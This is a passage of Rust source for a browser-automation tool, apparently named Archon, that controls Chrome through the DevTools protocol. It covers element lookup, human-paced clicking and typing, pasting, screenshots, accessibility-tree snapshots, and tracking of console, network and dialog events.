                        suggested = tag + (el.type ? '[type="' + el.type + '"]' : '');
                    }}
                    return {{
                        tag,
                        id: el.id || '',
                        name: el.name || '',
                        type: el.type || '',
                        role: el.getAttribute('role') || '',
                        aria_label: ariaLabel,
                        placeholder: el.placeholder || '',
                        label: (el.labels && el.labels[0] && el.labels[0].textContent) || '',
                        href,
                        text: (el.textContent || el.value || '').trim().slice(0, 60),
                        suggested_selector: suggested,
                    }};
                }});
                return {{ items }};
            }})()"#
        );
        let val = self.evaluate_raw(&expr).await?;
        if let Some(err) = val.get("error").and_then(|v| v.as_str()) {
            bail!("{err}");
        }
        if let Some(items) = val.get("items").and_then(|v| v.as_array()) {
            return Ok(items.clone());
        }
        if let Some(s) = val.as_str()
            && let Ok(parsed) = serde_json::from_str::<serde_json::Value>(s)
        {
            if let Some(err) = parsed.get("error").and_then(|v| v.as_str()) {
                bail!("{err}");
            }
            if let Some(items) = parsed.get("items").and_then(|v| v.as_array()) {
                return Ok(items.clone());
            }
        }
        Ok(vec![])
    }

    /// Locate elements matching a natural-language `description` (optionally scoped
    /// to `scope`), returning top ranked candidates with unique CSS selectors.
    async fn locate_elements(
        &self,
        description: &str,
        scope: Option<&str>,
        limit: usize,
    ) -> Result<Vec<serde_json::Value>> {
        let desc_js = js_str(&description.to_lowercase());
        let scope_js = scope
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(js_str)
            .unwrap_or_else(|| "null".to_string());

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const desc = {desc_js};
                const scopeSel = {scope_js};
                let root = document;
                if (scopeSel !== null) {{
                    try {{
                        root = document.querySelector(scopeSel);
                    }} catch (e) {{
                        return {{ error: 'Invalid scope CSS selector ' + JSON.stringify(scopeSel) + ': ' + String(e) }};
                    }}
                    if (!root) {{
                        return {{ error: 'Scope element ' + JSON.stringify(scopeSel) + ' not found.' }};
                    }}
                }}
                const terms = desc.split(/\s+/).map(t => t.trim()).filter(t => t.length > 0);
                if (terms.length === 0) return {{ items: [] }};

                const candidateSel = 'button, a, input, textarea, select, [role="button"], [role="menuitem"], [role="tab"], [role="link"], [role="combobox"], [aria-label], [data-testid], img[alt]';
                const candidates = __archonQueryAllDeep(root, candidateSel).filter(__archonIsVisible);

                const scored = [];
                for (const el of candidates) {{
                    const ariaLabel = el.getAttribute('aria-label') || '';
                    const title = el.getAttribute('title') || '';
                    const placeholder = el.placeholder || '';
                    const alt = el.getAttribute('alt') || '';
                    const testId = el.getAttribute('data-testid') || '';
                    const labelText = (el.labels && el.labels[0] && el.labels[0].textContent) || '';
                    const text = (el.textContent || el.value || '').trim().slice(0, 200);
                    const cls = (typeof el.className === 'string' ? el.className : '') || '';
                    const tag = el.tagName.toLowerCase();

                    const primary = [ariaLabel, title, placeholder, alt, testId, el.id || '', el.name || '', labelText]
                        .join(' ').toLowerCase();
                    const secondary = [text, cls, tag].join(' ').toLowerCase();

                    let score = 0;
                    for (const t of terms) {{
                        if (t.length === 1) {{
                            const re = new RegExp('(^|\\W)' + t.replace(/[.*+?^${{}}()|[\]\\]/g, '\\$&') + '($|\\W)');
                            if (re.test(primary)) score += 2;
                            else if (re.test(secondary)) score += 1;
                        }} else {{
                            if (primary.includes(t)) score += t.length * 2;
                            else if (secondary.includes(t)) score += t.length;
                        }}
                    }}
                    if (score === 0) continue;

                    if (['button', 'a', 'input', 'textarea', 'select'].includes(tag) || el.getAttribute('role') === 'button' || el.getAttribute('role') === 'menuitem') {{
                        score += 1;
                    }}

                    const built = __archonBuildSelector(el);
                    const entry = {{
                        score,
                        tag,
                        text: text.slice(0, 60),
                        aria_label: ariaLabel,
                        selector: built.selector,
                    }};
                    if (built.in_shadow) {{
                        entry.in_shadow = true;
                        entry.shadow_host = built.shadow_host;
                    }}
                    scored.push(entry);
                }}

                scored.sort((a, b) => b.score - a.score);
                return {{ items: scored.slice(0, {limit}) }};
            }})()"#
        );
        let val = self.evaluate_raw(&expr).await?;
        if let Some(err) = val.get("error").and_then(|v| v.as_str()) {
            bail!("{err}");
        }
        if let Some(items) = val.get("items").and_then(|v| v.as_array()) {
            return Ok(items.clone());
        }
        Ok(vec![])
    }

    async fn wait_for_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        match target {
            ElementTarget::Selector {
                selector,
                scope: None,
            } => self.wait_for_selector(selector, timeout).await,
            ElementTarget::Selector {
                selector,
                scope: Some(sc),
            } => {
                let sc_js = js_str(sc);
                let sel_js = js_str(selector);
                let expr = format!(
                    r#"(() => {{
                        {JS_DOM_HELPERS}
                        let root;
                        try {{
                            root = document.querySelector({sc_js});
                        }} catch (e) {{
                            return {{ kind: 'scope_invalid', detail: String(e) }};
                        }}
                        if (!root) return {{ kind: 'scope_missing' }};
                        try {{
                            const found = root.querySelector({sel_js}) || __archonQueryAllDeep(root, {sel_js})[0] || null;
                            return {{ kind: found !== null ? 'found' : 'missing' }};
                        }} catch (e) {{
                            return {{ kind: 'invalid', detail: String(e) }};
                        }}
                    }})()"#
                );
                let deadline = Instant::now() + timeout;
                loop {
                    let probe = self.evaluate_raw(&expr).await?;
                    match probe
                        .get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("missing")
                    {
                        "found" => return Ok(()),
                        "scope_invalid" => {
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(self.selector_error(sc, true, detail, None, None).await);
                        }
                        "invalid" => {
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(self
                                .selector_error(selector, true, detail, None, Some(sc))
                                .await);
                        }
                        "scope_missing" => {
                            if Instant::now() > deadline {
                                return Err(self
                                    .selector_error(sc, false, None, Some(timeout.as_secs()), None)
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                        _ => {
                            if Instant::now() > deadline {
                                return Err(self
                                    .selector_error(
                                        selector,
                                        false,
                                        None,
                                        Some(timeout.as_secs()),
                                        Some(sc),
                                    )
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            }
            ElementTarget::Label { label, scope } => {
                let scope_js = scope.map(js_str).unwrap_or_else(|| "null".to_string());
                let label_js = js_str(label);
                let expr = format!(
                    r#"(() => {{
                        {JS_DOM_HELPERS}
                        const scopeSel = {scope_js};
                        let root = document;
                        if (scopeSel !== null) {{
                            try {{
                                root = document.querySelector(scopeSel);
                            }} catch (e) {{
                                return {{ kind: 'scope_invalid', detail: String(e) }};
                            }}
                            if (!root) return {{ kind: 'scope_missing' }};
                        }}
                        return {{ kind: __archonFindByLabel(root, {label_js}) !== null ? 'found' : 'missing' }};
                    }})()"#
                );
                let deadline = Instant::now() + timeout;
                loop {
                    let probe = self.evaluate_raw(&expr).await?;
                    match probe
                        .get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("missing")
                    {
                        "found" => return Ok(()),
                        "scope_invalid" => {
                            let sc = scope.unwrap_or("");
                            let detail = probe.get("detail").and_then(|v| v.as_str());
                            return Err(self.selector_error(sc, true, detail, None, None).await);
                        }
                        "scope_missing" => {
                            if Instant::now() > deadline {
                                let sc = scope.unwrap_or("");
                                return Err(self
                                    .selector_error(sc, false, None, Some(timeout.as_secs()), None)
                                    .await);
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                        _ => {
                            if Instant::now() > deadline {
                                let elements =
                                    self.list_interactive_elements(15, None, scope).await.ok();
                                let el_list = match elements {
                                    Some(ref list) => serde_json::to_string_pretty(list)
                                        .unwrap_or_else(|_| "(unable to enumerate elements)".into()),
                                    None => {
                                        "(unable to enumerate elements — the page may be restricted)"
                                            .into()
                                    }
                                };
                                let scope_note = scope
                                    .map(|sc| format!(" within scope '{sc}'"))
                                    .unwrap_or_default();
                                bail!(
                                    "No visible element with label \"{label}\"{scope_note} found within {}s.\n\nAvailable interactive elements (first 15):\n{el_list}",
                                    timeout.as_secs()
                                );
                            }
                            sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            }
        }
    }

    async fn wait_for_selector(&self, sel: &str, timeout: Duration) -> Result<()> {
        // Tri-state probe: `found`, `missing` (valid selector, nothing yet — may
        // render late, so keep waiting), or `invalid` (the selector itself is not
        // parseable and can never match, so fail fast). Catching the throw in-page
        // lets us tell the two failure modes apart and attach a useful diagnostic
        // to both, instead of surfacing a raw CDP `SyntaxError`.
        let escaped = js_str(sel);
        let expr = format!(
            r#"(() => {{
                try {{
                    return {{kind: document.querySelector({escaped}) !== null ? 'found' : 'missing'}};
                }} catch (e) {{
                    return {{kind: 'invalid', detail: String(e)}};
                }}
            }})()"#
        );
        let deadline = Instant::now() + timeout;
        loop {
            let probe = self.evaluate_raw(&expr).await?;
            match probe
                .get("kind")
                .and_then(|v| v.as_str())
                .unwrap_or("missing")
            {
                "found" => return Ok(()),
                "invalid" => {
                    let detail = probe.get("detail").and_then(|v| v.as_str());
                    return Err(self.selector_error(sel, true, detail, None, None).await);
                }
                // 'missing' (or unexpected) — the element may render late; wait.
                _ => {
                    if Instant::now() > deadline {
                        return Err(self
                            .selector_error(sel, false, None, Some(timeout.as_secs()), None)
                            .await);
                    }
                    sleep(Duration::from_millis(200)).await;
                }
            }
        }
    }

    /// Build a diagnostic `Error` for a failed selector lookup, appending a
    /// bounded, best-effort menu of visible interactive elements so the caller
    /// can self-correct. Enumeration failure never masks the real problem: the
    /// menu degrades to a note while the original message is preserved.
    async fn selector_error(
        &self,
        sel: &str,
        invalid: bool,
        detail: Option<&str>,
        waited_secs: Option<u64>,
        scope: Option<&str>,
    ) -> anyhow::Error {
        let elements = match self.list_interactive_elements(15, None, scope).await {
            Ok(list) => Some(list),
            Err(e) => {
                warn!("failed to enumerate elements for selector diagnostics: {e}");
                None
            }
        };
        anyhow::anyhow!(format_selector_error(
            sel,
            invalid,
            detail,
            waited_secs,
            elements.as_deref()
        ))
    }

    async fn read_target_text(
        &self,
        target: ElementTarget<'_>,
        timeout: Duration,
    ) -> Result<String> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();
        let expr = format!(
            "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; return el?.textContent ?? ''; }})()"
        );
        let val = self.evaluate_raw(&expr).await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_selector_text(&self, sel: &str, timeout: Duration) -> Result<String> {
        self.read_target_text(
            ElementTarget::Selector {
                selector: sel,
                scope: None,
            },
            timeout,
        )
        .await
    }

    async fn read_page_text(&self) -> Result<String> {
        let val = self.evaluate_raw("document.body?.innerText ?? ''").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_selection(&self) -> Result<String> {
        let val = self
            .evaluate_raw("window.getSelection()?.toString() ?? ''")
            .await?;
        Ok(val.as_str().unwrap_or("").trim().to_string())
    }

    async fn get_outer_html(&self) -> Result<String> {
        let val = self
            .evaluate_raw("document.documentElement.outerHTML")
            .await?;
        val.as_str()
            .map(str::to_owned)
            .ok_or_else(|| anyhow::anyhow!("document outerHTML was not a string"))
    }

    async fn target_center_coords(
        &self,
        target: ElementTarget<'_>,
        action_verb: &str,
    ) -> Result<(f64, f64)> {
        let resolve = target.resolve_js_expr();
        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const el = {resolve};
                if (!el) return null;
                el.scrollIntoView({{block:'center'}});
                const r = el.getBoundingClientRect();
                return {{x: r.x + r.width/2, y: r.y + r.height/2, w: r.width, h: r.height}};
            }})()"#
        );
        let desc = target.display();
        let coords = self.evaluate_raw(&expr).await?;
        let x = coords.get("x").and_then(|v| v.as_f64()).ok_or_else(|| {
            anyhow::anyhow!("Element {desc} is no longer available to {action_verb}")
        })?;
        let y = coords.get("y").and_then(|v| v.as_f64()).ok_or_else(|| {
            anyhow::anyhow!("Element {desc} is no longer available to {action_verb}")
        })?;
        let w = coords.get("w").and_then(|v| v.as_f64()).unwrap_or(0.0);
        let h = coords.get("h").and_then(|v| v.as_f64()).unwrap_or(0.0);

        let max_jitter = (f64::min(w, h) / 2.0 - 1.0).max(0.0);
        Ok((x + jitter_px(max_jitter), y + jitter_px(max_jitter)))
    }

    async fn hover_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        self.wait_for_target(target, timeout).await?;
        let (cx, cy) = self.target_center_coords(target, "hover").await?;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseMoved", "x": cx, "y": cy,
                "button": "none", "clickCount": 0
            }),
        )
        .await?;

        // Give hover-revealed menus/tooltips a moment to render.
        sleep(human_delay(120, 300)).await;
        Ok(())
    }

    async fn click_target(&self, target: ElementTarget<'_>, timeout: Duration) -> Result<()> {
        // Resolve the element first so an invalid selector or a missing one
        // surfaces the same self-correcting diagnostic as `type`/`read`.
        self.wait_for_target(target, timeout).await?;
        let (cx, cy) = self.target_center_coords(target, "click").await?;

        // Simulate cursor movement to the target before clicking.
        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseMoved", "x": cx, "y": cy,
                "button": "none", "clickCount": 0
            }),
        )
        .await?;

        // Brief pause between cursor arrival and press (human micro-hesitation).
        sleep(human_delay(30, 80)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mousePressed", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Randomized press duration (50-150 ms) instead of instant release.
        sleep(human_delay(50, 150)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseReleased", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Wait for any navigation triggered by the click to settle.
        // Give the browser a moment to start the transition, then poll
        // document.readyState until the new page is fully loaded.
        sleep(Duration::from_millis(150)).await;
        let deadline = Instant::now() + Duration::from_secs(15);
        loop {
            let state = self.evaluate_raw("document.readyState").await?;
            if state.as_str() == Some("complete") {
                return Ok(());
            }
            if Instant::now() > deadline {
                // Not necessarily an error — the click may not have
                // triggered a full navigation. Return Ok regardless.
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }
    }

    async fn type_target(
        &self,
        target: ElementTarget<'_>,
        text: &str,
        clear: bool,
        timeout: Duration,
    ) -> Result<()> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();

        // Focus the element.
        self.evaluate_raw(&format!(
            "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; el?.focus(); }})()"
        ))
        .await?;

        // Clear if requested.
        if clear {
            self.evaluate_raw(&format!(
                r#"(() => {{
                    {JS_DOM_HELPERS}
                    const el = {resolve};
                    if (el) {{ el.value = ''; el.dispatchEvent(new Event('input', {{bubbles:true}})); }}
                }})()"#
            ))
            .await?;
        }

        // Insert text via CDP Input domain with human-like pacing.
        // Short text (≤200 chars): per-character with 30-120 ms gaps.
        // Long text (>200 chars): word-chunked with 80-200 ms gaps to
        // keep total time reasonable while still looking organic.
        if text.len() <= 200 {
            for ch in text.chars() {
                self.send_cmd(
                    "Input.insertText",
                    serde_json::json!({"text": ch.to_string()}),
                )
                .await?;
                sleep(human_delay(30, 120)).await;
            }
        } else {
            // Word-chunked: split on spaces, insert each word + trailing space.
            let words = text.split_inclusive(' ');
            for word in words {
                self.send_cmd("Input.insertText", serde_json::json!({"text": word}))
                    .await?;
                sleep(human_delay(80, 200)).await;
            }
        }
        Ok(())
    }

    /// Paste text into an input, textarea, or contenteditable element by
    /// setting the value directly (bypassing per-keystroke insertion), so
    /// large payloads are inserted instantaneously.
    ///
    /// Returns `true` when the target was a contenteditable element: rich
    /// editors track their own internal state and may ignore or revert the
    /// programmatic change, so the caller should temper the confirmation.
    async fn paste_target(
        &self,
        target: ElementTarget<'_>,
        text: &str,
        clear: bool,
        timeout: Duration,
    ) -> Result<bool> {
        self.wait_for_target(target, timeout).await?;
        let resolve = target.resolve_js_expr();
        let escaped_text = js_str(text);
        let clear_flag = if clear { "true" } else { "false" };

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const el = {resolve};
                if (!el) return false;
                el.focus();
                const text = {escaped_text};
                const clear = {clear_flag};

                if (el instanceof HTMLInputElement || el instanceof HTMLTextAreaElement) {{
                    const proto = el instanceof HTMLTextAreaElement
                        ? window.HTMLTextAreaElement.prototype
                        : window.HTMLInputElement.prototype;
                    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
                    const next = clear ? text : (el.value + text);
                    if (setter) {{
                        setter.call(el, next);
                    }} else {{
                        el.value = next;
                    }}
                    el.dispatchEvent(new Event('input', {{ bubbles: true }}));
                    el.dispatchEvent(new Event('change', {{ bubbles: true }}));
                    return 'input';
                }}

                if (el.isContentEditable) {{
                    if (clear) {{
                        el.textContent = text;
                    }} else {{
                        const span = document.createElement('span');
                        span.textContent = text;
                        el.appendChild(span);
                    }}
                    el.dispatchEvent(new InputEvent('input', {{
                        bubbles: true,
                        inputType: 'insertText',
                        data: text,
                    }}));
                    return 'contenteditable';
                }}

                return false;
            }})()"#
        );

        let desc = target.display();
        match self.evaluate_raw(&expr).await?.as_str() {
            Some("input") => Ok(false),
            Some("contenteditable") => Ok(true),
            _ => bail!("Element {desc} is not an input, textarea, or contenteditable element"),
        }
    }

    async fn remove_target(
        &self,
        target: ElementTarget<'_>,
        ancestors: u32,
        all: bool,
        timeout: Duration,
    ) -> Result<String> {
        self.wait_for_target(target, timeout).await?;

        let collect_expr = match target {
            ElementTarget::Selector { selector, scope } if all => {
                let sel_js = js_str(selector);
                let root_expr = match scope {
                    Some(sc) => format!("document.querySelector({})", js_str(sc)),
                    None => "document".to_string(),
                };
                format!(
                    "(() => {{ const r = {root_expr}; return r ? __archonQueryAllDeep(r, {sel_js}) : []; }})()"
                )
            }
            _ => {
                let resolve = target.resolve_js_expr();
                format!("(() => {{ const el = {resolve}; return el ? [el] : []; }})()")
            }
        };

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const matches = {collect_expr};
                if (!matches || matches.length === 0) {{
                    return {{ error: 'No matching elements found to remove.' }};
                }}
                const up = {ancestors};
                const targets = new Set();
                for (const m of matches) {{
                    let cur = m;
                    for (let i = 0; i < up; i++) {{
                        if (!cur.parentElement) {{
                            return {{ error: 'Cannot walk up ' + up + ' ancestor(s): reached root.' }};
                        }}
                        cur = cur.parentElement;
                    }}
                    if (cur === document.body || cur === document.documentElement) {{
                        return {{ error: 'Refusing to remove <' + cur.tagName.toLowerCase() + '> (ancestors=' + up + ' walked too far).' }};
                    }}
                    targets.add(cur);
                }}
                const removed = [];
                for (const el of targets) {{
                    const desc = '<' + el.tagName.toLowerCase() + (el.id ? '#' + el.id : '') + '>';
                    el.remove();
                    removed.push(desc);
                }}
                return {{ count: removed.length, removed: removed.slice(0, 10) }};
            }})()"#
        );

        let val = self.evaluate_raw(&expr).await?;
        if let Some(err) = val.get("error").and_then(|v| v.as_str()) {
            bail!("{err}");
        }
        let count = val.get("count").and_then(|v| v.as_u64()).unwrap_or(0);
        let removed: Vec<&str> = val
            .get("removed")
            .and_then(|v| v.as_array())
            .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
            .unwrap_or_default();
        if count == 1 && !removed.is_empty() {
            Ok(format!("Removed {}.", removed[0]))
        } else {
            let suffix = if count as usize > removed.len() {
                format!(" (showing first {})", removed.len())
            } else {
                String::new()
            };
            Ok(format!(
                "Removed {count} element(s){suffix}: {}",
                removed.join(", ")
            ))
        }
    }

    async fn press_key(
        &self,
        key: &str,
        target: Option<ElementTarget<'_>>,
        timeout: Duration,
    ) -> Result<()> {
        if let Some(t) = target {
            self.wait_for_target(t, timeout).await?;
            let resolve = t.resolve_js_expr();
            self.evaluate_raw(&format!(
                "(() => {{ {JS_DOM_HELPERS} const el = {resolve}; el?.focus(); }})()"
            ))
            .await?;
        }

        let spec = key_event_spec(key);
        let down_type = if spec.text.is_some() {
            "keyDown"
        } else {
            "rawKeyDown"
        };
        let mut down_params = serde_json::json!({
            "type": down_type,
            "key": spec.key,
            "windowsVirtualKeyCode": spec.vk,
            "nativeVirtualKeyCode": spec.vk,
        });
        if !spec.code.is_empty() {
            down_params["code"] = serde_json::json!(spec.code);
        }
        if let Some(ref text) = spec.text {
            down_params["text"] = serde_json::json!(text);
        }
        self.send_cmd("Input.dispatchKeyEvent", down_params).await?;

        sleep(human_delay(40, 100)).await;

        let mut up_params = serde_json::json!({
            "type": "keyUp",
            "key": spec.key,
            "windowsVirtualKeyCode": spec.vk,
            "nativeVirtualKeyCode": spec.vk,
        });
        if !spec.code.is_empty() {
            up_params["code"] = serde_json::json!(spec.code);
        }
        self.send_cmd("Input.dispatchKeyEvent", up_params).await?;
        Ok(())
    }

    async fn evaluate(&self, script: &str) -> Result<serde_json::Value> {
        // `Runtime.evaluate` runs in the global scope where `return` is a
        // SyntaxError. If the script uses top-level `return`, wrap it in an IIFE.
        let expr = if has_return_statement(script) {
            format!("(() => {{ {script} }})()")
        } else {
            script.to_string()
        };
        self.evaluate_raw(&expr).await
    }

    async fn screenshot(&self, sel: Option<&str>, full_page: bool) -> Result<Vec<u8>> {
        let params = if let Some(s) = sel {
            let escaped = js_str(s);
            let box_expr = format!(
                r#"(() => {{
                    const el = document.querySelector({escaped});
                    if (!el) return null;
                    el.scrollIntoView();
                    const r = el.getBoundingClientRect();
                    return {{x:r.x, y:r.y, width:r.width, height:r.height}};
                }})()"#
            );
            let rect = self.evaluate_raw(&box_expr).await?;
            serde_json::json!({
                "format": "png",
                "clip": {
                    "x": rect.get("x").cloned().unwrap_or(serde_json::json!(0)),
                    "y": rect.get("y").cloned().unwrap_or(serde_json::json!(0)),
                    "width": rect.get("width").cloned().unwrap_or(serde_json::json!(1440)),
                    "height": rect.get("height").cloned().unwrap_or(serde_json::json!(900)),
                    "scale": 1
                }
            })
        } else if full_page {
            serde_json::json!({"format": "png", "captureBeyondViewport": true})
        } else {
            serde_json::json!({"format": "png"})
        };

        let result = self.send_cmd("Page.captureScreenshot", params).await?;
        let b64 = result
            .get("data")
            .and_then(|d| d.as_str())
            .context("CDP screenshot response had no 'data' field")?;
        use base64::Engine;
        base64::engine::general_purpose::STANDARD
            .decode(b64)
            .context("Failed to decode CDP screenshot base64")
    }

    async fn snapshot_ax_tree(&self) -> Result<String> {
        self.send_cmd("Accessibility.enable", serde_json::json!({}))
            .await?;

        let res = async {
            let frame_tree = self
                .send_cmd("Page.getFrameTree", serde_json::json!({}))
                .await?;
            let frame_id = frame_tree
                .pointer("/frameTree/frame/id")
                .and_then(|v| v.as_str());

            let params = match frame_id {
                Some(id) => serde_json::json!({ "frameId": id }),
                None => serde_json::json!({}),
            };
            self.send_cmd("Accessibility.getFullAXTree", params).await
        }
        .await;

        let _ = self
            .send_cmd("Accessibility.disable", serde_json::json!({}))
            .await;

        let tree = res?;
        let nodes = tree
            .get("nodes")
            .and_then(|v| v.as_array())
            .context("CDP Accessibility.getFullAXTree response had no 'nodes' array")?;

        Ok(format_ax_tree(nodes))
    }

    async fn current_url(&self) -> Result<String> {
        let val = self.evaluate_raw("location.href").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn title(&self) -> Result<String> {
        let val = self.evaluate_raw("document.title").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn is_alive(&self) -> bool {
        timeout(Duration::from_secs(2), self.evaluate_raw("'alive'"))
            .await
            .is_ok_and(|res| res.is_ok())
    }

    async fn close(&self) -> Result<()> {
        if let Some(job_id) = self.take_managed_job() {
            // Archon owns this Chrome instance — stop it with the session.
            match ProcessRegistry::global().kill(&job_id).await {
                Ok(msg) => debug!("Stopped managed CDP Chrome: {msg}"),
                Err(e) => debug!("Failed to stop managed CDP Chrome job {job_id}: {e}"),
            }
        } else {
            // Attached to the user's own browser — never kill it. The
            // WebSocket connection closes when the CdpSession is dropped.
            debug!("CDP session closed (Chrome left running)");
        }
        Ok(())
    }
}

/// JS hook injected into every attached page target so Chrome pushes real-time
/// tab visibility and focus transitions to `BrowserEventHub` via `Runtime.bindingCalled`.
const JS_VISIBILITY_HOOK: &str = r#"(() => {
    const readState = () => ({
        state: document.visibilityState || 'hidden',
        focused: typeof document.hasFocus === 'function' ? document.hasFocus() : false,
        url: location.href || '',
        title: document.title || '',
    });
    if (!window.__archonFocusHooked) {
        window.__archonFocusHooked = true;
        const report = (reason) => {
            try {
                if (typeof window.__archonVisibility === 'function') {
                    const s = readState();
                    window.__archonVisibility(JSON.stringify({
                        state: s.state,
                        focused: s.focused,
                        reason,
                        url: s.url,
                        title: s.title,
                    }));
                }
            } catch (_) {}
        };
        document.addEventListener('visibilitychange', () => report('visibilitychange'), true);
        window.addEventListener('focus', () => report('focus'), true);
        window.addEventListener('pageshow', () => report('pageshow'), true);
        report('init');
    }
    return readState();
})()"#;

fn now_epoch_ms() -> i64 {
    chrono::Utc::now().timestamp_millis()
}

fn push_capped<T>(buf: &mut VecDeque<T>, item: T, cap: usize) {
    if cap == 0 {
        return;
    }
    if buf.len() >= cap {
        buf.pop_front();
    }
    buf.push_back(item);
}

fn should_ignore_page_url(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    lower.starts_with("devtools://") || lower.starts_with("chrome-extension://")
}

/// Format CDP `Runtime.consoleAPICalled` arguments into a readable message.
fn format_cdp_console_args(args: &[serde_json::Value]) -> String {
    let mut parts = Vec::with_capacity(args.len());
    for arg in args {
        if let Some(val) = arg.get("value") {
            match val {
                serde_json::Value::String(s) => parts.push(s.clone()),
                other => parts.push(other.to_string()),
            }
        } else if let Some(desc) = arg.get("description").and_then(|v| v.as_str()) {
            parts.push(desc.to_string());
        } else if let Some(unser) = arg.get("unserializableValue").and_then(|v| v.as_str()) {
            parts.push(unser.to_string());
        } else if let Some(ty) = arg.get("type").and_then(|v| v.as_str()) {
            parts.push(format!("[{ty}]"));
        }
    }
    parts.join(" ")
}

/// Extract `(message, url, line_number)` from CDP `Runtime.exceptionThrown` `exceptionDetails`.
fn format_cdp_exception(details: &serde_json::Value) -> (String, Option<String>, Option<i64>) {
    let desc = details
        .pointer("/exception/description")
        .and_then(|v| v.as_str())
        .or_else(|| details.pointer("/exception/value").and_then(|v| v.as_str()))
        .or_else(|| details.get("text").and_then(|v| v.as_str()))
        .unwrap_or("Uncaught exception")
        .to_string();
    let url = details
        .get("url")
        .and_then(|v| v.as_str())
        .filter(|s| !s.is_empty())
        .map(str::to_owned);
    let line = details
        .get("lineNumber")
        .and_then(|v| v.as_i64())
        .map(|l| l + 1); // CDP lineNumber is 0-based
    (desc, url, line)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
enum DialogPolicy {
    Manual,
    AutoAccept,
    AutoDismiss,
}

impl DialogPolicy {
    fn as_str(self) -> &'static str {
        match self {
            Self::Manual => "manual",
            Self::AutoAccept => "auto_accept",
            Self::AutoDismiss => "auto_dismiss",
        }
    }
}

#[derive(Debug, Clone)]
struct TrackedTarget {
    id: String,
    title: String,
    url: String,
    visible: bool,
    focused: bool,
    is_loading: bool,
    last_visible_at: Option<Instant>,
    last_focused_at: Option<Instant>,
    last_navigation_at: Option<Instant>,
    last_load_finished_at: Option<Instant>,
}

impl TrackedTarget {
    fn new(id: String, title: String, url: String) -> Self {
        Self {
            id,
            title,
            url,
            visible: false,
            focused: false,
            is_loading: false,
            last_visible_at: None,
            last_focused_at: None,
            last_navigation_at: None,
            last_load_finished_at: None,
        }
    }
}

#[derive(Debug, Clone, Serialize)]
struct BrowserEventRecord {
    seq: u64,
    timestamp_ms: i64,
    category: String,
    event: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    target_id: Option<String>,
    summary: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    details: Option<serde_json::Value>,
}

#[derive(Debug, Clone, Serialize)]
struct ConsoleEntry {
    seq: u64,
    timestamp_ms: i64,
    target_id: String,
    level: String,
    message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    url: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    line: Option<i64>,
}

#[derive(Debug, Clone)]
struct InFlightRequest {
    target_id: String,
    method: String,
    url: String,
    resource_type: String,
    started_at: Instant,
    started_at_ms: i64,
    status: Option<u64>,
    mime_type: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
struct NetworkEntry {
    seq: u64,
    timestamp_ms: i64,
    target_id: String,
    method: String,
    url: String,
    resource_type: String,
    state: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    status: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    mime_type: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    duration_ms: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    encoded_bytes: Option<f64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    error_text: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
struct DialogInfo {
    target_id: String,
    dialog_type: String,
    message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    default_prompt: Option<String>,
    url: String,
    opened_at_ms: i64,
}

#[derive(Debug, Clone, Serialize)]
struct DownloadInfo {
    guid: String,
    url: String,
    suggested_filename: String,
    state: String,
    received_bytes: f64,
    total_bytes: f64,
    updated_at_ms: i64,
}

#[derive(Debug, Clone, Default)]
struct TargetBadges {
    visible: bool,
    focused: bool,
    loading: bool,
    has_dialog: bool,
    in_flight_requests: usize,
    console_errors: usize,
}

#[derive(Debug, Clone, Default)]
struct HubSummaryCounts {
    tracked_targets: usize,
    total_events: usize,
    console_errors: usize,
    in_flight_requests: usize,
    failed_requests: usize,
    active_downloads: usize,
    dialog_policy: &'static str,
}

#[derive(Debug, Clone, Serialize)]
struct IdleWaitReport {
    target_id: String,
    settled: bool,
    elapsed_ms: u64,
    idle_window_ms: u64,
